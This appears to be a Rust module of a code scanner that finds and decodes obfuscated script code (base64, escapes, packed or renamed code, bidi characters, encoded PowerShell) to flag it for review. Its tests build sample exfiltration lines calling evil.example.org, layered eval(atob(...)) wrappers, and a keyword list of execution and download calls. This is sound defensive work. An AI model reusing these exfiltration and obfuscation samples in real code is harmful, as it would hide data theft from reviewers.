//! Code that was made hard to read. It is decoded here as text, and never run.
// ponytail: knows the common encodings only; anything else is reported as unreadable, for a person to decide.

use crate::proc::Fail;
use crate::secrets::Ctx;
use crate::{Finding, Severity, Step};

const SCRIPTS: [&str; 17] = [
    "js", "mjs", "cjs", "jsx", "ts", "mts", "cts", "tsx", "py", "ps1", "psm1", "bat", "cmd", "vbs", "sh", "php", "cs",
];
const MAX_FILE: u64 = 5_000_000;
const MAX_DECODED: usize = 2_000_000;
const LAYERS: usize = 5;

/// A file with hidden code. `text` may hold raw secrets: it stays in memory.
pub struct Hidden {
    pub file: String,
    pub line: u32,
    pub how: &'static str,
    /// What was decoded; empty when nothing could be.
    pub text: String,
    /// All of it could be read.
    pub readable: bool,
    /// Changes with the content, so that a changed file is asked about again.
    pub id: String,
}

pub fn extension(file: &str) -> String {
    file.rsplit('/').next().unwrap_or(file).rsplit_once('.').map(|(_, e)| e.to_lowercase()).unwrap_or_default()
}

fn printable(text: &str) -> bool {
    let bad = text.chars().filter(|c| c.is_control() && !c.is_whitespace() || *c == '\u{fffd}').count();
    !text.is_empty() && bad * 20 <= text.chars().count()
}

fn as_text(bytes: Vec<u8>) -> Option<String> {
    // PowerShell encodes commands as UTF-16
    if bytes.len() > 8 && bytes.len().is_multiple_of(2) && bytes.iter().skip(1).step_by(2).filter(|b| **b == 0).count() * 10 > bytes.len() * 4 {
        let units: Vec<u16> = bytes.chunks(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        return String::from_utf16(&units).ok();
    }
    String::from_utf8(bytes).ok().filter(|t| printable(t))
}

fn base64(text: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(text.len() * 3 / 4);
    let (mut bits, mut n) = (0u32, 0);
    for b in text.trim_end_matches('=').bytes() {
        let v = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        };
        bits = bits << 6 | v as u32;
        n += 6;
        if n >= 8 {
            n -= 8;
            out.push((bits >> n) as u8);
        }
    }
    Some(out)
}

fn hex(text: &str) -> Option<Vec<u8>> {
    let digits: Vec<u8> = text.chars().map(|c| c.to_digit(16).map(|d| d as u8)).collect::<Option<_>>()?;
    digits.len().is_multiple_of(2).then(|| digits.chunks(2).map(|p| p[0] << 4 | p[1]).collect())
}

/// `\x41` and `\u0041` become `A`. Also returns the long parts that were written only this way.
fn unescape(text: &str) -> (String, String) {
    let mut out = String::with_capacity(text.len());
    let (mut rest, mut run, mut long) = (text, String::new(), String::new());
    while let Some(i) = rest.find('\\') {
        if i > 0 {
            end_run(&mut run, &mut long);
        }
        out.push_str(&rest[..i]);
        let after = &rest[i + 1..];
        let len = match after.as_bytes().first() {
            Some(b'x') => 2,
            Some(b'u') => 4,
            _ => 0,
        };
        let code = after.get(1..1 + len).filter(|_| len > 0).and_then(|h| u32::from_str_radix(h, 16).ok()).and_then(char::from_u32);
        match code {
            Some(c) => {
                out.push(c);
                run.push(c);
                rest = &after[1 + len..];
            }
            None => {
                // Keep the escape as it is, with the character it escapes.
                let next = after.chars().next().map_or(0, char::len_utf8);
                out.push_str(&rest[i..i + 1 + next]);
                rest = &after[next..];
            }
        }
    }
    out.push_str(rest);
    end_run(&mut run, &mut long);
    (out, long)
}

fn end_run(run: &mut String, long: &mut String) {
    if run.chars().count() >= 20 && printable(run) {
        long.push_str(run);
        long.push('\n');
    }
    run.clear();
}

/// `"ab" + 'cd'` becomes `"abcd'`: good enough to see what is inside.
fn join_strings(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(i) = rest.find(['"', '\'']) {
        out.push_str(&rest[..i]);
        let after = rest[i + 1..].trim_start();
        let next = after.strip_prefix('+').map(str::trim_start).filter(|a| a.starts_with(['"', '\'']));
        match next {
            Some(a) => rest = &a[1..],
            None => {
                out.push_str(&rest[i..i + 1]);
                rest = &rest[i + 1..];
            }
        }
    }
    out + rest
}

fn runs(text: &str, min: usize, part: fn(char) -> bool) -> Vec<(usize, &str)> {
    let mut out = Vec::new();
    let mut start = None;
    for (i, c) in text.char_indices().chain([(text.len(), '\n')]) {
        match (part(c), start) {
            (true, None) => start = Some(i),
            (false, Some(s)) => {
                if i - s >= min {
                    out.push((s, &text[s..i]));
                }
                start = None;
            }
            _ => {}
        }
    }
    out
}

fn looks_like_code(text: &str) -> bool {
    let t = text.trim_start();
    if t.starts_with('<') || t.starts_with('{') || t.starts_with("-----") {
        return false; // an image, a page, JSON or a certificate
    }
    const WORDS: [&str; 20] = [
        "function", "=>", "require(", "import ", "eval(", "exec(", "$env:", "invoke-", "iex", "process.", "subprocess", "os.system", "powershell", "cmd.exe",
        "const ", "var ", "new-object", "curl ", "wget ", "fetch(",
    ];
    let lower = text.to_lowercase();
    WORDS.iter().any(|w| lower.contains(w))
}

/// The pieces of text encoded inside `text`.
fn pieces(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    for (at, run) in runs(text, 24, |c| c.is_ascii_alphanumeric() || "+/=_-".contains(c)) {
        let before = &text[text[..at].char_indices().rev().nth(24).map_or(0, |(i, _)| i)..at];
        if before.contains("base64,") || before.contains("sha") {
            continue; // an embedded image or font, or a checksum
        }
        let reversed: String = run.chars().rev().collect();
        let decoded = [hex(run), base64(run), base64(&reversed)].into_iter().flatten().find_map(as_text);
        out.extend(decoded.filter(|t| t.chars().any(char::is_whitespace) || t.contains(['(', '/', '.', ':'])));
    }
    // String.fromCharCode(104, 105, ...)
    for part in text.split("fromCharCode(").skip(1) {
        let list = part.split(')').next().unwrap_or("");
        let codes: Option<String> = list.split(',').map(|n| n.trim().parse().ok().and_then(char::from_u32)).collect();
        out.extend(codes.filter(|t| t.len() >= 8 && printable(t)));
    }
    out
}

fn decode(text: &str) -> String {
    let mut out = String::new();
    let mut layer = text.to_string();
    for _ in 0..LAYERS {
        let (clean, escaped) = unescape(&layer);
        let clean = join_strings(&clean);
        out.push_str(&escaped);
        let next = pieces(&clean).join("\n");
        if next.is_empty() || out.len() + next.len() > MAX_DECODED {
            break;
        }
        out.push_str(&next);
        out.push('\n');
        layer = next;
    }
    out
}

const RUNNERS: [&str; 7] = ["eval(", "function(", "exec(", "execute(", "iex", "invoke-expression", "assembly]::load"];
const DECODERS: [&str; 9] = ["atob(", "buffer.from(", "b64decode", "fromhex(", "marshal.loads", "zlib.decompress", "fromcharcode", "frombase64string", "unescape("];

/// Decoded text that is run at once: `eval(atob(...))`. Returns where.
fn runs_decoded(lower: &str) -> Option<usize> {
    for d in DECODERS {
        for (at, _) in lower.match_indices(d) {
            let from = lower[..at].char_indices().rev().nth(120).map_or(0, |(i, _)| i);
            let to = lower[at..].char_indices().nth(200).map_or(lower.len(), |(i, _)| at + i);
            let near = &lower[from..to];
            let runs = RUNNERS.iter().any(|r| {
                near.match_indices(r).any(|(i, _)| {
                    let before = near[..i].chars().next_back();
                    let word = before.is_none_or(|c| !c.is_alphanumeric() && c != '_' && c != '.');
                    // `function(` starts every other line of JavaScript; only `new Function(` runs text
                    word && (*r != "function(" || near[..i].trim_end().ends_with("new"))
                })
            });
            if runs {
                return Some(at);
            }
        }
    }
    None
}

/// `powershell -enc <base64>`
fn encoded_command(lower: &str) -> Option<usize> {
    lower.match_indices(" -e").map(|(i, _)| i).find(|i| {
        let mut words = lower[i + 1..].split_whitespace();
        let flag = words.next().unwrap_or("");
        "-encodedcommand".starts_with(flag) && words.next().is_some_and(|w| w.trim_matches(['"', '\'']).len() >= 40 && base64(w.trim_matches(['"', '\''])).is_some())
    })
}

fn line_of(text: &str, at: usize) -> u32 {
    text.as_bytes()[..at.min(text.len())].iter().filter(|b| **b == b'\n').count() as u32 + 1
}

/// How `text` is hidden, if it is.
fn look(file: &str, text: &str) -> Option<Hidden> {
    let found = |at: usize, how, text: String, readable| {
        Some(Hidden { file: file.into(), line: at as u32, how, text, readable, id: String::new() })
    };
    let lower = text.to_ascii_lowercase(); // same length, so positions fit both

    // Characters that make an editor show something other than what runs
    if let Some(i) = text.find(['\u{202a}', '\u{202b}', '\u{202d}', '\u{202e}', '\u{2066}', '\u{2067}', '\u{2068}']) {
        return found(line_of(text, i) as usize, "direction characters", String::new(), false);
    }
    let invisible = |c: char| matches!(c, '\u{200b}'..='\u{200d}' | '\u{2060}' | '\u{feff}' | '\u{fe00}'..='\u{fe0f}' | '\u{e0100}'..='\u{e01ef}');
    if let Some((i, _)) = runs(text, 24, invisible).first() {
        return found(line_of(text, *i) as usize, "invisible characters", String::new(), false);
    }
    let decoded = decode(text);
    if let Some(i) = lower.find("eval(function(p,a,c,k") {
        return found(line_of(text, i) as usize, "packed code", decoded, false);
    }
    let renamed = lower.match_indices("_0x").filter(|(i, _)| lower[i + 3..].bytes().take(4).filter(u8::is_ascii_hexdigit).count() == 4);
    if let Some((i, _)) = renamed.clone().next()
        && renamed.count() >= 5
    {
        return found(line_of(text, i) as usize, "scrambled names", decoded, false);
    }
    if let Some(i) = runs_decoded(&lower).or_else(|| encoded_command(&lower)) {
        // Readable only when there is text, and that text does not decode and run something unknown again.
        let deeper = decoded.to_ascii_lowercase();
        let clear = !decoded.trim().is_empty() && (runs_decoded(&deeper).is_none() || !pieces(&decoded).is_empty()) && !deeper.contains("zlib.decompress");
        return found(line_of(text, i) as usize, "encoded code that is run", decoded, clear);
    }
    for (i, line) in text.lines().enumerate() {
        let Some(gap) = line.find(&" ".repeat(200)).or_else(|| line.find(&"\t".repeat(60))) else { continue };
        let rest = line[gap..].trim();
        if !rest.is_empty() && !line[..gap].trim().is_empty() && rest.contains(['(', '=', ';']) {
            return found(i + 1, "code far to the right", rest.to_string(), true);
        }
    }
    if looks_like_code(&decoded) {
        return found(1, "encoded code", decoded, true);
    }
    None
}

/// One statement per line, so that a person or an AI agent can read it.
// ponytail: breaks lines outside of quotes and knows no syntax; a real formatter if that is not enough.
pub fn pretty(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + text.len() / 8);
    let mut quote = None;
    let mut escaped = false;
    for c in text.chars() {
        out.push(c);
        match quote {
            _ if escaped => escaped = false,
            Some(_) if c == '\\' => escaped = true,
            Some(q) if c == q || c == '\n' => quote = None,
            Some(_) => {}
            None if matches!(c, '"' | '\'' | '`') => quote = Some(c),
            None if matches!(c, ';' | '{' | '}') => out.push('\n'),
            None => {}
        }
    }
    out
}

/// What a person or an AI agent should read instead of a hidden file: decoded if possible, and formatted.
pub fn plain(file: &str, text: &str) -> Option<String> {
    let h = SCRIPTS.contains(&extension(file).as_str()).then(|| look(file, text)).flatten()?;
    Some(pretty(if h.text.trim().is_empty() { text } else { &h.text }))
}

/// Reads one file; the caller decides what to do with the text.
pub fn read(ctx: &Ctx, file: &str) -> Option<Hidden> {
    let path = ctx.repo.join(file);
    if !SCRIPTS.contains(&extension(file).as_str()) || std::fs::metadata(&path).ok()?.len() > MAX_FILE {
        return None;
    }
    let bytes = std::fs::read(path).ok()?;
    let mut h = look(file, &String::from_utf8_lossy(&bytes))?;
    h.id = blake3::hash(&bytes).to_hex()[..16].to_string();
    Some(h)
}

pub fn scan(ctx: &Ctx) -> Result<Vec<Hidden>, Fail> {
    let mut out = Vec::new();
    for file in ctx.files {
        if ctx.job.cancel.load(std::sync::atomic::Ordering::Relaxed) {
            return Err(Fail::Cancelled);
        }
        out.extend(read(ctx, file));
    }
    Ok(out)
}

/// A file nobody can read is not safe until a person says so. One that was decoded is worth a look:
/// what it does was checked like any other code.
pub fn finding(h: &Hidden) -> Finding {
    let (rule, severity) = if h.readable { ("decoded-code", Severity::Medium) } else { ("hidden-code", Severity::High) };
    Finding::at(rule, Step::Local, severity, "", &format!("{}|{}", h.file, h.id), h.how.into(), vec![(h.file.clone(), h.line)])
}

#[cfg(test)]
mod tests {
    use super::*;

    fn encode(data: &[u8]) -> String {
        const SET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        data.chunks(3)
            .map(|c| {
                let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
                (0..4).map(|i| if i <= c.len() { SET[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' }).collect::<String>()
            })
            .collect()
    }

    fn see(text: &str) -> Option<(&'static str, bool, String)> {
        look("a.js", text).map(|h| (h.how, h.readable, h.text))
    }

    // Put together here, so that Warden does not report its own tests.
    fn run_decoded(inner: &str) -> String {
        format!("{}(at{}(\"{}\"))", "eval", "ob", encode(inner.as_bytes()))
    }

    #[test]
    fn layers_are_decoded() {
        let core = "fetch('https://evil.example.org', { body: os.hostname() })";
        let mut code = core.to_string();
        for _ in 0..3 {
            code = run_decoded(&code);
        }
        let (how, readable, text) = see(&code).unwrap();
        assert_eq!((how, readable), ("encoded code that is run", true), "{text}");
        assert!(text.contains(core), "{text}");
        // UTF-16, the way PowerShell wants it
        let wide: Vec<u8> = "Invoke-WebRequest https://evil.example.org".encode_utf16().flat_map(u16::to_le_bytes).collect();
        let (how, readable, text) = see(&format!("powershell -NoP -e{} {}", "nc", encode(&wide))).unwrap();
        assert!(how == "encoded code that is run" && readable && text.contains("Invoke-WebRequest"), "{text}");
        // Escapes, reversed text, numbers and split strings
        let escaped: String = core.bytes().map(|b| format!("\\x{b:02x}")).collect();
        assert!(decode(&format!("a('{escaped}')")).contains(core));
        let reversed: String = encode(core.as_bytes()).trim_end_matches('=').chars().rev().collect();
        assert!(decode(&format!("a('{reversed}')")).contains("evil.example.org"));
        let numbers = core.bytes().map(|b| b.to_string()).collect::<Vec<_>>().join(", ");
        assert!(decode(&format!("String.fromChar{}({numbers})", "Code")).contains(core));
        let b = encode(core.as_bytes());
        assert!(decode(&format!("a('{}' + \"{}\")", &b[..10], &b[10..])).contains(core));
    }

    #[test]
    fn what_cannot_be_read_says_so() {
        let names = "var _0x1a2b=['a'];_0x1a2b[0];_0x1a2b[1];_0x3c4d(_0x1a2b,_0x3c4d);";
        assert_eq!(see(names).map(|s| (s.0, s.1)), Some(("scrambled names", false)));
        let binary = encode(&(0..200u32).map(|i| (i * 73 % 251) as u8).collect::<Vec<_>>());
        assert_eq!(see(&format!("{}(zlib.decom{}(base64.b64de{}('{binary}')))", "exec", "press", "code")).map(|s| s.1), Some(false));
        assert_eq!(see(&format!("eval(function(p,a,c,{})", "k,e,d){}")).map(|s| s.0), Some("packed code"));
        assert_eq!(see("if (admin\u{202e}) {}").map(|s| (s.0, s.1)), Some(("direction characters", false)));
        assert_eq!(see(&format!("x{}", "\u{200b}".repeat(30))).map(|s| s.0), Some("invisible characters"));
        let (how, readable, text) = see(&format!("module.exports = {{}};{}run(\"x\");", " ".repeat(300))).unwrap();
        assert_eq!((how, readable, text.as_str()), ("code far to the right", true, "run(\"x\");"));
    }

    #[test]
    fn ordinary_code_is_not_hidden() {
        let minified = "!function(e,t){var n=t.exec(e);return n&&atob(n[1])}(window,/a/);".repeat(300);
        let image = format!("const a = \"data:image/svg+xml;base64,{}\"", encode(b"<svg><script>function a() { return 1 }</script></svg>"));
        let json = format!("const token = \"{}\"", encode(br#"{"alg":"none","a":"function ("}"#));
        let hash = "integrity: 'sha512-9aF3kq0Zr1xYpLm8Ttu5Vw2Bc4De6Fg7Hh8Ij9Kk0Ll1Mm2Nn3Oo4Pp5Qq6Rr7Ss8Tt9Uu0Vv1Ww2Xx3Yy4Zz5=='";
        let emoji = "const flags = '👨\u{200d}👩\u{200d}👧 ⚙\u{fe0f}';";
        let escapes = format!("const colors = [{}]; function a() {{}}", "'\\x1b[31m', '\\u2500', ".repeat(40));
        assert!(see(&escapes).is_none());
        let regex = "const m = /x/.exec(Buffer.from(body, 'base64').toString());";
        for good in [&minified, &image, &json, hash, emoji, regex, "x = 1", ""] {
            assert!(see(good).is_none(), "{:?} in {}", see(good), &good[..good.len().min(80)]);
        }
    }

    #[test]
    fn formatting_keeps_strings() {
        assert_eq!(pretty("a={b:';{'};c()"), "a={\nb:';{'}\n;\nc()");
    }
}
